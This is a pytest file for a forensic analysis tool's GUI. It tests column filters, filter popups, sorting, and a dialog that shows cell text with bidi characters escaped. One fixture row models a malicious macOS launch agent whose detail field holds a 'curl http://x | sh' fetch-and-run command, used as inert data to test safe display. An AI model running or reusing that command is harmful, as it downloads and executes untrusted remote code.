# FILE: tests/test_gui_column_filter.py
"""Excel-style column filters, cell text window and double click to file preview (T-040i)."""
import os

import pytest

from analizator.gui.column_filter import ColumnFilters, search

ROWS = [
    {"id": 1, "kind": "launch_agent", "module": "detect.launchd", "path": "/Library/LaunchAgents/evil.plist",
     "detail": '{"cmd": "/bin/sh -c \'curl http://x | sh\'", "bidi": "a\\u202eb"}'},
    {"id": 2, "kind": "launch_agent", "module": "detect.launchd", "path": "/missing.plist", "detail": "x"},
    {"id": 3, "kind": "quarantine", "module": "macos.quarantine", "path": "/note.txt", "detail": ""},
    {"id": 4, "kind": "quarantine", "module": "macos.quarantine", "path": None, "detail": "y"},
]


def test_filters_narrow_choices_of_other_columns():
    f = ColumnFilters()
    assert f.choices(ROWS, "kind") == [("launch_agent", 2), ("quarantine", 2)]
    assert f.choices(ROWS, "path")[0] == ("", 1)  # None counts as empty
    f.set("kind", {"quarantine"})
    assert [r["id"] for r in f.apply(ROWS)] == [3, 4]
    assert f.choices(ROWS, "kind") == [("launch_agent", 2), ("quarantine", 2)]  # own column not narrowed
    assert f.choices(ROWS, "module") == [("macos.quarantine", 2)]
    f.set("path", {""})
    assert [r["id"] for r in f.apply(ROWS)] == [4]
    f.set("kind", None)
    assert f.active("path") and not f.active("kind")
    f.clear()
    assert not f and len(f.apply(ROWS)) == 4
    assert search(["Curl", "wget", "xcurl"], " CURL ") == ["Curl", "xcurl"]


pytest.importorskip("PySide6")
os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

from PySide6.QtWidgets import QApplication  # noqa: E402

from analizator.gui import filter_popup  # noqa: E402
from analizator.gui.cell_dialog import CellDialog, full_text  # noqa: E402
from analizator.gui.tables import FilterTable  # noqa: E402

COLUMNS = [("kind", "Kind"), ("module", "Module"), ("path", "Path"), ("detail", "Detail")]


@pytest.fixture(scope="module")
def qapp():
    return QApplication.instance() or QApplication([])


def _table(rows=ROWS):
    table = FilterTable(COLUMNS)
    table.set_rows(list(rows))
    return table


def test_popup_check_list_search_and_select_all(qapp):
    table = _table()
    popup = table.filter_popup(0)
    assert popup.list.count() == 2 and popup.all_box.isChecked()
    assert popup.selection() is None  # everything checked = no filter
    popup.list.item(0).setCheckState(filter_popup.Qt.CheckState.Unchecked)
    assert not popup.all_box.isChecked() and popup.selection() == {"quarantine"}
    popup.search.setText("LAUNCH")  # Excel: a search keeps only its (checked) matches
    assert popup.list.count() == 1 and popup.selection() == {"launch_agent"}
    popup._select_all(False)
    assert popup.selection() == frozenset()
    popup.search.clear()
    assert popup.selection() == {"quarantine"}  # back to the state before searching
    popup._clear()
    assert popup.selection() is None


def test_table_column_filter_header_and_clear(qapp):
    table = _table()
    table.set_column_filter("kind", frozenset({"launch_agent"}))
    assert table.model.rowCount() == 2 and table.model.headerData(0, filter_popup.Qt.Orientation.Horizontal)\
        .endswith("▼")
    assert not table.clear_filters.isHidden()
    table.filter.setText("missing")
    table.apply()
    assert [r["id"] for r in table.model.rows] == [2]
    popup = table.filter_popup(1)  # values of other columns come from the filtered rows
    assert [popup.list.item(i).text() for i in range(popup.list.count())] == ["detect.launchd  (1)"]
    table.clear_column_filters()
    assert table.model.rowCount() == 1 and table.clear_filters.isHidden()


def test_popup_caps_long_lists(qapp, monkeypatch):
    monkeypatch.setattr(filter_popup, "MAX_ITEMS", 3)
    table = _table([{"kind": f"k{i}"} for i in range(10)])
    popup = table.filter_popup(0)
    assert popup.list.count() == 3 and "7" in popup.more.text()
    popup._select_all(False)
    popup.search.setText("k1")
    assert popup.selection() == {"k1"}


def test_double_click_shows_full_text_safely(qapp):
    table = _table()
    table.open_cell(0, 3)
    dialog = table.findChild(CellDialog)
    assert dialog is not None and dialog.isVisible()
    text = dialog.cell_view.toPlainText()
    assert "curl http://x | sh" in text and '"cmd"' in text and "‮" not in text and "\\u202e" in text
    assert "Module:\ndetect.launchd" in dialog.row_view.toPlainText()
    dialog.tabs.setCurrentWidget(dialog.cell_view)
    assert dialog.copy() == text and QApplication.clipboard().text() == text
    assert full_text("[1, 2") == "[1, 2" and full_text("plain") == "plain"
    dialog.close()


def test_double_click_path_opens_file_preview(qapp, tmp_path, monkeypatch):
    from test_gui_flow import FakeFs

    from analizator import commands_fs
    from analizator.gui import runner
    from analizator.gui.app import MainWindow

    monkeypatch.setattr(commands_fs, "FS_FACTORY", lambda img, part: FakeFs())
    monkeypatch.setattr(commands_fs, "USE_WORKER", False)
    monkeypatch.setattr(runner, "IN_PROCESS", True)
    img = tmp_path / "disk.dd"
    img.write_bytes(bytes(64 * 512))
    win = MainWindow(image=str(img))
    try:
        win.artifacts.set_rows(list(ROWS))
        col = [k for k, _ in win.artifacts.model.columns].index("path")
        win.tabs.setCurrentWidget(win.artifacts)
        win.artifacts.open_cell(0, col)  # a file of the volume: its own preview window (T-062)
        assert [w.path for w in win.files.windows] == ["/Library/LaunchAgents/evil.plist"]
        assert "<plist/>" in win.files.windows[0].tabs.text_pane.text_view.toPlainText()
        win.files.close_windows()
        win.tabs.setCurrentWidget(win.artifacts)
        win.artifacts.open_cell(1, col)  # not in the volume: text window with "Show file"
        dialog = win.artifacts.findChild(CellDialog)
        assert win.tabs.currentWidget() is win.artifacts and dialog.show_button is not None
        dialog.show_button.click()
        assert not dialog.note.isHidden()
        dialog.close()
    finally:
        win.close()


def test_popup_sort_buttons_sort_the_table(qapp, monkeypatch):
    table = _table()
    popup = table.filter_popup(2)
    popup._sort(True)
    assert popup.result() and popup.sort is True and popup.selection() is None
    monkeypatch.setattr(filter_popup.FilterPopup, "exec", lambda self: (self._sort(True), 1)[1])
    table.column_filter_dialog(0)  # "kind", descending (stable)
    assert [r["id"] for r in table.model.rows] == [3, 4, 1, 2]
    assert table.model.headerData(0, filter_popup.Qt.Orientation.Horizontal).endswith("↓")
    table.sort_column("path")
    assert [r["id"] for r in table.model.rows] == [1, 2, 3, 4]  # missing path last
